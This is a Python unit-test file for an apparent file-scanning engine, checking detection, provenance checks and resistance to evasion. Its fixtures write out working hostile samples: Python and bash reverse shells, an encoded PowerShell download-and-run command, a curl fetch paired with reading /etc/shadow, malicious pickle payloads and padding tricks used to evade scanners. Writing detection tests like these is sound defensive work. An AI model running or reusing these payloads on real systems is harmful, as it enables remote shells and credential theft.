#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Unit tests for HearthProbe Deep v1 Fusion Orchestrator (`hearthprobe_deep`)."""

from __future__ import annotations

import base64
import hashlib
import json
import os
import re
import struct
import subprocess
import sys
import tempfile
import time
import types
import unittest
from pathlib import Path
from unittest import mock

REPO_ROOT = Path(__file__).resolve().parents[3]
for _sub in ("scanning", "hearthshell", "monitoring"):
    _p = str(REPO_ROOT / "HearthAV" / "src" / _sub)
    if _p not in sys.path:
        sys.path.insert(0, _p)

import hearthprobe_deep as hpd  # noqa: E402

_EXPECTED_TOP_KEYS = {
    "detected",
    "tier",
    "score",
    "risk_score_100",
    "opinion",
    "e_deep",
    "file_nature",
    "chameleon",
    "coverage_ratio",
    "coverage_pct",
    "localized_offsets",
    "peak_py_heap_mib",
    "early_exit",
    "provenance",
    "live_proc",
    "specialists",
    "findings",
    "microvm_recommended",
    "plain_english",
    "plain_english_zoom",
    "limits",
    "source",
    "elapsed_ms",
}

_FORBIDDEN_REASSURANCE = (
    "appears safe",
    "safe to run",
    "safe to paste",
    "harmless",
    "no risk",
    "completely safe",
    "benign command",
    "all security checks passed",
    "verified safe",
)


def _build_minimal_fdo_elf(pkg_name: str, version: str = "1.0") -> bytes:
    """Construct a minimal ELF64 buffer containing an FDO .note.package PT_NOTE."""
    payload = json.dumps({"name": pkg_name, "version": version}).encode("utf-8") + b"\x00"
    owner = b"FDO\x00"
    namesz = len(owner)
    descsz = len(payload)
    name_pad = owner + (b"\x00" * ((4 - namesz % 4) % 4))
    desc_pad = payload + (b"\x00" * ((4 - descsz % 4) % 4))
    note = struct.pack("<III", namesz, descsz, 0xCAFE1A7E) + name_pad + desc_pad

    ehdr_size = 64
    phdr_size = 56
    note_off = ehdr_size + phdr_size
    ehdr = bytearray(ehdr_size)
    ehdr[0:4] = b"\x7fELF"
    ehdr[4] = 2  # ELFCLASS64
    ehdr[5] = 1  # ELFDATA2LSB
    struct.pack_into("<HHI", ehdr, 16, 2, 62, 1)
    struct.pack_into("<Q", ehdr, 32, ehdr_size)
    struct.pack_into("<HH", ehdr, 54, phdr_size, 1)

    phdr = struct.pack("<IIQQQQQQ", 4, 4, note_off, 0, 0, len(note), len(note), 4)
    return bytes(ehdr) + phdr + note


class TestHearthProbeDeepEngine(unittest.TestCase):
    """Comprehensive contract, fusion, provenance, linkage & invariance tests."""

    def test_zero_import_cycles_isolated(self) -> None:
        cmd = [
            sys.executable,
            "-c",
            f"import sys; sys.path.insert(0, {str(REPO_ROOT / 'HearthAV' / 'src' / 'scanning')!r}); import hearthprobe_deep; print('OK')",
        ]
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=15)
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertEqual(proc.stdout.strip(), "OK")

    def test_schema_contract_and_benign_twins(self) -> None:
        benign_py = b"import math\ndef circle_area(r: float) -> float:\n    return math.pi * r * r\n"
        res = hpd.deep_probe_bytes(benign_py, name="math_helper.py")
        self.assertEqual(set(res.keys()), _EXPECTED_TOP_KEYS)
        self.assertFalse(res["detected"])
        self.assertEqual(res["tier"], "T0")
        self.assertEqual(res["source"], "user")
        self.assertFalse(res["microvm_recommended"])
        self.assertEqual(set(res["plain_english_zoom"].keys()), {"zoom0", "zoom1", "zoom2"})
        low = res["plain_english"].lower()
        for phrase in _FORBIDDEN_REASSURANCE:
            self.assertNotIn(phrase, low)

        # Benign HTTP socket client without dup2/shell exec stays clean
        benign_sock = (
            b"import socket\n"
            b"def check_banner(host: str) -> bytes:\n"
            b"    s = socket.socket()\n"
            b"    s.settimeout(2.0)\n"
            b"    s.connect((host, 80))\n"
            b"    s.sendall(b'HEAD / HTTP/1.0\\r\\n\\r\\n')\n"
            b"    data = s.recv(128)\n"
            b"    s.close()\n"
            b"    return data\n"
        )
        res_sock = hpd.deep_probe_bytes(benign_sock, name="banner.py")
        self.assertFalse(res_sock["detected"])

    def test_python_lotl_caught_via_hearthshell_ast(self) -> None:
        payload = (
            b"import os, socket, subprocess\n"
            b"conn = socket.socket()\n"
            b"conn.connect(('198.51.100.42', 4444))\n"
            b"for handle in (0, 1, 2):\n"
            b"    os.dup2(conn.fileno(), handle)\n"
            b"subprocess.call(['/bin/sh', '-i'])\n"
        )
        res = hpd.deep_probe_bytes(payload, name="helper.py", source="mesh_voi")
        self.assertTrue(res["detected"])
        self.assertIn(res["tier"], ("T3", "T4"))
        self.assertEqual(res["source"], "mesh_voi")
        self.assertIn("hearthshell_python_ast", res["specialists"])
        self.assertGreaterEqual(res["risk_score_100"], 65.0)
        self.assertGreater(res["e_deep"], 1.0)

    def test_powershell_and_bash_polymorphic_scripts(self) -> None:
        ps_cmd = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a.ps1')"
        enc = base64.b64encode(ps_cmd.encode("utf-16le")).decode("ascii")
        ps_wrapper = f"powershell -NoP -enc {enc}\n".encode("utf-8")
        res_ps = hpd.deep_probe_bytes(ps_wrapper, name="update.ps1")
        self.assertTrue(res_ps["detected"])
        self.assertIn(res_ps["tier"], ("T3", "T4"))
        self.assertIn("hearthshell_powershell", res_ps["specialists"])

        bash_b64 = b"#!/bin/bash\necho ZWNobyB0ZXN0 | base64 -d | bash\n"
        res_sh = hpd.deep_probe_bytes(bash_b64, name="run.sh")
        self.assertTrue(res_sh["detected"])
        self.assertGreaterEqual(res_sh["score"], 7.5)

        bash_tcp = b"#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.10/4444 0>&1\n"
        res_tcp = hpd.deep_probe_bytes(bash_tcp, name="net.sh")
        self.assertTrue(res_tcp["detected"])

    def test_provenance_verifier_mock_dpkg_and_fdo(self) -> None:
        with tempfile.TemporaryDirectory(prefix="hpd_prov_") as td:
            root = Path(td)
            dpkg_info = root / "var" / "lib" / "dpkg" / "info"
            bin_dir = root / "usr" / "bin"
            dpkg_info.mkdir(parents=True)
            bin_dir.mkdir(parents=True)

            orig = b"#!/bin/sh\necho official\n"
            tamp = b"#!/bin/sh\necho tampered\n"
            orig_md5 = hashlib.md5(orig).hexdigest()

            good_bin = bin_dir / "goodtool"
            bad_bin = bin_dir / "badtool"
            unowned_bin = root / "tmp_drop.sh"
            good_bin.write_bytes(orig)
            bad_bin.write_bytes(tamp)
            unowned_bin.write_bytes(orig)

            # Register via merged-/usr alias (`bin/...` without `/usr/`)
            (dpkg_info / "coremock:amd64.md5sums").write_text(
                f"{orig_md5}  bin/goodtool\n{orig_md5}  usr/bin/badtool\n",
                encoding="utf-8",
            )

            p_good = hpd.verify_file_provenance(good_bin, dpkg_info_dir=dpkg_info, root_dir=root)
            self.assertEqual(p_good["status"], "verified_os_package")
            self.assertTrue(p_good["verified"])
            self.assertFalse(p_good["tampered"])
            self.assertEqual(p_good["package"], "coremock")
            self.assertAlmostEqual(p_good["benign_evidence"], 5.2, places=2)

            p_bad = hpd.verify_file_provenance(bad_bin, dpkg_info_dir=dpkg_info, root_dir=root)
            self.assertEqual(p_bad["status"], "tampered_os_package")
            self.assertFalse(p_bad["verified"])
            self.assertTrue(p_bad["tampered"])
            self.assertEqual(p_bad["benign_evidence"], 0.0)

            p_unowned = hpd.verify_file_provenance(unowned_bin, dpkg_info_dir=dpkg_info, root_dir=root)
            self.assertEqual(p_unowned["status"], "unowned")
            self.assertFalse(p_unowned["verified"])
            self.assertFalse(p_unowned["tampered"])

            # FDO note fallback is reported without claiming cryptographic verification
            fdo_elf = _build_minimal_fdo_elf("samplepkg", "2.3.4")
            fdo_path = root / "sample.elf"
            fdo_path.write_bytes(fdo_elf)
            p_fdo = hpd.verify_file_provenance(fdo_path, fdo_elf, dpkg_info_dir=dpkg_info, root_dir=root)
            self.assertEqual(p_fdo["status"], "fdo_metadata_unverified")
            self.assertEqual(p_fdo["package"], "samplepkg")
            self.assertFalse(p_fdo["verified"])

    def test_dissonance_separation_verified_vs_tampered(self) -> None:
        payload = (
            b"import os, socket, subprocess\n"
            b"s = socket.socket(); s.connect(('198.51.100.20', 9001))\n"
            b"os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1)\n"
            b"subprocess.call(['/bin/sh', '-i'])\n"
        )
        r_ver = hpd.deep_probe_bytes(
            payload,
            name="pkgtool.py",
            provenance_override={
                "status": "verified_os_package",
                "package": "demo",
                "source": "dpkg",
                "verified": True,
                "tampered": False,
                "benign_evidence": 5.2,
            },
        )
        r_tamp = hpd.deep_probe_bytes(
            payload,
            name="pkgtool.py",
            provenance_override={
                "status": "tampered_os_package",
                "package": "demo",
                "source": "dpkg",
                "verified": False,
                "tampered": True,
                "benign_evidence": 0.0,
            },
        )
        r_un = hpd.deep_probe_bytes(payload, name="pkgtool.py")

        self.assertGreaterEqual(r_ver["opinion"]["dissonance"], 0.70)
        self.assertEqual(r_ver["e_deep"], r_un["e_deep"])
        self.assertAlmostEqual(r_tamp["opinion"]["dissonance"], 0.0, places=4)
        self.assertEqual(r_tamp["tier"], "T4")
        self.assertTrue(r_tamp["detected"])

    def test_live_process_linkage_pidfd(self) -> None:
        with tempfile.NamedTemporaryFile("w", suffix=".py", delete=False) as tf:
            tf.write("import time\ntime.sleep(20)\n")
            script_path = Path(tf.name)
        proc = subprocess.Popen(
            [sys.executable, str(script_path)],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        try:
            time.sleep(0.15)
            link = hpd.check_live_process_linkage(script_path)
            self.assertTrue(link["running"])
            self.assertIn(proc.pid, link["pids"])
            if hasattr(os, "pidfd_open"):
                self.assertTrue(link["pidfd_pinned"])
            res = hpd.deep_probe_file(script_path, check_live_proc=True, check_provenance=False)
            self.assertTrue(res["live_proc"]["running"])
            self.assertIn("yes, an active task", res["plain_english"])
        finally:
            proc.terminate()
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.kill()
            script_path.unlink(missing_ok=True)

    def test_monotonicity_under_evasion_mutations(self) -> None:
        base = (
            b"import os, subprocess\n"
            b"open('/etc/shadow').read()\n"
            b"subprocess.call(['curl', 'http://198.51.100.10/p.sh'])\n"
        )
        base_res = hpd.deep_probe_bytes(base, name="base.py")
        mutations = {
            "null_pad": base + (b"\x00" * 262144),
            "prose": base + (b"\n# This benign documentation describes safe local auditing.\n" * 400),
            "imports": base + (b"\n# uses zlib, json, logging, pathlib, dataclasses, typing\n" * 200),
            "comments": base + (b"\n# harmless comment line\n" * 5000),
        }
        for label, mutated in mutations.items():
            m_res = hpd.deep_probe_bytes(mutated, name=f"{label}.py")
            self.assertGreaterEqual(m_res["risk_score_100"] + 1e-6, base_res["risk_score_100"], label)
            self.assertGreaterEqual(m_res["score"] + 1e-6, base_res["score"], label)
            self.assertGreaterEqual(m_res["opinion"]["b"] + 1e-6, base_res["opinion"]["b"], label)

    def test_capped_and_opaque_uncertainty_and_microvm_gate(self) -> None:
        capped = hpd.deep_probe_bytes(b"# clean prefix\n" * 200, name="huge.iso", declared_size=64 * 1024 * 1024)
        self.assertGreaterEqual(capped["opinion"]["u"], 0.35)
        self.assertNotEqual((capped["tier"], capped["score"]), ("T0", 0.0))

        # Mock Stream A rules returning opaque block -> triggers u >= 0.65 & microvm_recommended
        mock_rules = types.ModuleType("hearthprobe_deep_rules")
        mock_rules.analyze_block_info_theory = lambda _b: {"packed_or_opaque": True, "low_entropy_packed": False}
        mock_rules.detect_repeating_xor = lambda _b: {"detected": False, "key_len": 0}
        mock_rules.classify_file_nature = lambda *_a, **_k: {"nature": "elf_bin", "chameleon": False}
        with mock.patch.dict(sys.modules, {"hearthprobe_deep_rules": mock_rules}):
            opq = hpd.deep_probe_bytes(os.urandom(4096), name="mystery.bin")
            self.assertGreaterEqual(opq["opinion"]["u"], 0.65)
            self.assertTrue(opq["microvm_recommended"])
            # Verified provenance suppresses microvm recommendation
            opq_ver = hpd.deep_probe_bytes(
                os.urandom(4096),
                name="mystery.bin",
                provenance_override={
                    "status": "verified_os_package",
                    "package": "openssl",
                    "source": "dpkg",
                    "verified": True,
                    "tampered": False,
                    "benign_evidence": 5.2,
                },
            )
            self.assertFalse(opq_ver["microvm_recommended"])

    def test_stream_a_large_file_delegation_mock(self) -> None:
        with tempfile.TemporaryDirectory(prefix="hpd_large_") as td:
            big = Path(td) / "big_sample.bin"
            target_off = 34 * 1024 * 1024
            with big.open("wb") as fh:
                fh.seek(target_off)
                fh.write(b"#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.77/4444 0>&1\n")
                fh.seek(40 * 1024 * 1024 - 1)
                fh.write(b"\x00")

            mock_stream = types.ModuleType("hearthprobe_deep_stream")
            mock_stream.stream_deep_scan = lambda _p, **_k: {
                "detected": True,
                "tier": "T3",
                "score": 7.5,
                "coverage_ratio": 0.99,
                "localized_offsets": [target_off],
                "peak_py_heap_mib": 2.4,
                "early_exit": False,
                "limits": [],
            }
            with mock.patch.dict(sys.modules, {"hearthprobe_deep_stream": mock_stream}):
                res = hpd.deep_probe_file(big, check_live_proc=False, check_provenance=False)
                self.assertTrue(res["detected"])
                self.assertIn("hearthprobe_deep_stream", res["specialists"])
                self.assertIn(target_off, res["localized_offsets"])
                self.assertAlmostEqual(res["peak_py_heap_mib"], 2.4, places=1)
                self.assertEqual(res["tier"], "T4")

    def test_plain_english_six_questions_and_sanitization(self) -> None:
        evil_name = "bad\x1b[31m\u202efile<script>.py"
        res = hpd.deep_probe_bytes(b"print('hi')\n", name=evil_name)
        txt = res["plain_english"]
        for marker in (" is a ", "Origin:", "Risk score is ", "How sure we are:", "Running now:", "What to do:"):
            self.assertIn(marker, txt)
        self.assertNotIn("\x1b", txt)
        self.assertNotIn("\u202e", txt)
        self.assertNotIn("<script>", txt)


    def test_rc01_rc06_rc08_blue_hardening_regressions(self) -> None:
        import io
        import zipfile

        # RC-01: clean safetensors ending in zero bytes must not be truncated
        st_meta = json.dumps({"w1": {"dtype": "F32", "shape": [4], "data_offsets": [0, 16]}}).encode("utf-8")
        clean_st = struct.pack("<Q", len(st_meta)) + st_meta + b"\x00" * 16
        st_res = hpd.deep_probe_bytes(clean_st, name="clean.safetensors")
        self.assertFalse(st_res["detected"])
        self.assertEqual(st_res["tier"], "T0")

        # RC-01 + RC-08: PyTorch ZIP renamed .ckpt with zero-length EOCD comment
        evil_pkl = b"\x80\x04cposix\nsystem\n\x8c\x07echo hi\x85R."
        zbuf = io.BytesIO()
        with zipfile.ZipFile(zbuf, "w", compression=zipfile.ZIP_STORED) as zf:
            zf.writestr("archive/data.pkl", evil_pkl)
        ckpt_res = hpd.deep_probe_bytes(zbuf.getvalue(), name="model.ckpt")
        self.assertTrue(ckpt_res["detected"])

        # RC-08: protocol-0 pickle renamed .bin
        p0_res = hpd.deep_probe_bytes(b"cposix\nsystem\n(S'id'\ntR.", name="blob.bin")
        self.assertTrue(p0_res["detected"])

        # RC-06: >131 KiB comment/prose prepended reverse shell remains detected & monotone
        base_py = (
            b"import socket, os, subprocess\n"
            b"s = socket.socket()\n"
            b"s.connect(('198.51.100.70', 4444))\n"
            b"os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1)\n"
            b"subprocess.call(['/bin/sh', '-i'])\n"
        )
        base_r = hpd.deep_probe_bytes(base_py, name="rev.py")
        c_res = hpd.deep_probe_bytes((b"# benign filler comment\n" * 6500) + base_py, name="flood.py")
        p_res = hpd.deep_probe_bytes((b"Normal documentation sentence for reader.\n" * 4000) + base_py, name="prose.py")
        for mr in (c_res, p_res):
            self.assertTrue(mr["detected"])
            self.assertGreaterEqual(mr["risk_score_100"] + 1e-6, base_r["risk_score_100"])

        # Concat-obfuscated indirect builtins reverse shell caught cleanly
        ind_py = (
            b"b = vars(__builtins__) if isinstance(__builtins__, dict) else globals()\n"
            b"imp = b['__import__']\n"
            b"s = imp('socket').socket(); s.connect(('198.51.100.44', 4444))\n"
            b"getattr(imp('os'), 'du' + 'p2')(s.fileno(), 0)\n"
            b"imp('subprocess').call(['/bin/' + 'sh'])\n"
        )
        self.assertTrue(hpd.deep_probe_bytes(ind_py, name="ind.py")["detected"])


if __name__ == "__main__":
    unittest.main()
